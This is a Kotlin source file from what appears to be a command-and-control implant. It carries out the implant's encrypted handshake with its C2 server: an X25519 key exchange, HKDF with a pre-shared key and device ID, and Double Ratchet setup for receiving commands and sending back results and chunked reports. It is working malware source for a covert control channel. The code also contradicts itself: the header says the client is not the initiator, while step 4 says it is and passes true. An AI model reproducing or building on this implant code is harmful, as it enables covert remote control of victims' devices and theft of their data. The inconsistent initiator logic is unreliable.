package com.c2.implant.core

import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.put
import org.bouncycastle.crypto.agreement.X25519Agreement
import org.bouncycastle.crypto.generators.X25519KeyPairGenerator
import org.bouncycastle.crypto.params.X25519KeyGenerationParameters
import org.bouncycastle.crypto.params.X25519PrivateKeyParameters
import org.bouncycastle.crypto.params.X25519PublicKeyParameters
import java.security.SecureRandom

/**
 * Client-side X3DH-lite handshake. Sends dh_pub to the server handshake
 * route, receives server_dh_pub, derives the shared secret, and constructs
 * the Double Ratchet with weAreInitiator=false (server sends commands first).
 */
object Handshake {
    private val rng = SecureRandom()

    fun run(cfg: ImplantConfig, routes: RouteDeriver,
            http: HttpClient): DoubleRatchet? {
        // 1. Generate our X25519 keypair.
        val gen = X25519KeyPairGenerator()
        gen.init(X25519KeyGenerationParameters(rng))
        val kp = gen.generateKeyPair()
        val selfPriv = kp.private as X25519PrivateKeyParameters
        val selfPub = kp.public as X25519PublicKeyParameters

        // 2. POST { "dh_pub": b64(pub), "protocol_versions": [3,4],
        //          "capabilities": [...] }
        val body = buildJsonObject {
            put("dh_pub", CryptoLayer.b64(selfPub.encoded))
            put("protocol_versions",
                kotlinx.serialization.json.JsonArray(listOf(
                    kotlinx.serialization.json.JsonPrimitive(3),
                    kotlinx.serialization.json.JsonPrimitive(4))))
            put("capabilities",
                kotlinx.serialization.json.JsonArray(listOf(
                    kotlinx.serialization.json.JsonPrimitive("command_result"),
                    kotlinx.serialization.json.JsonPrimitive("chunked_report"),
                    kotlinx.serialization.json.JsonPrimitive("ratchet"))))
        }.toString().toByteArray()

        val resp = http.post("handshake", body)
        if (!resp.isSuccessful) {
            resp.close()
            return null
        }
        val respBody = resp.body?.string()
        resp.close()
        if (respBody.isNullOrBlank()) return null

        val obj = J.json.parseToJsonElement(respBody).jsonObject
        val serverPubB64 = obj["server_dh_pub"]?.jsonPrimitive?.content
            ?: return null
        val serverPub = CryptoLayer.b64d(serverPubB64)
        if (serverPub.size != 32) return null

        // 3. shared = HKDF(DH(self_priv, server_pub) || psk,
        //                  salt=deviceId, info="c2-x3dh-v1", len=32)
        val remote = X25519PublicKeyParameters(serverPub, 0)
        val agr = X25519Agreement()
        agr.init(selfPriv)
        val dhOut = ByteArray(agr.agreementSize)
        agr.calculateAgreement(remote, dhOut, 0)

        val ikm = dhOut + cfg.psk.toByteArray()
        val shared = CryptoLayer.hkdf(
            ikm,
            cfg.deviceId.toByteArray(),
            "c2-x3dh-v1".toByteArray(),
            32,
        )

        // 4. Build the ratchet. Client is the initiator.
        return DoubleRatchet.init(
            sharedSecret = shared,
            localPriv = selfPriv.encoded,
            localPub = selfPub.encoded,
            remotePub = serverPub,
            weAreInitiator = true,
        )
    }
}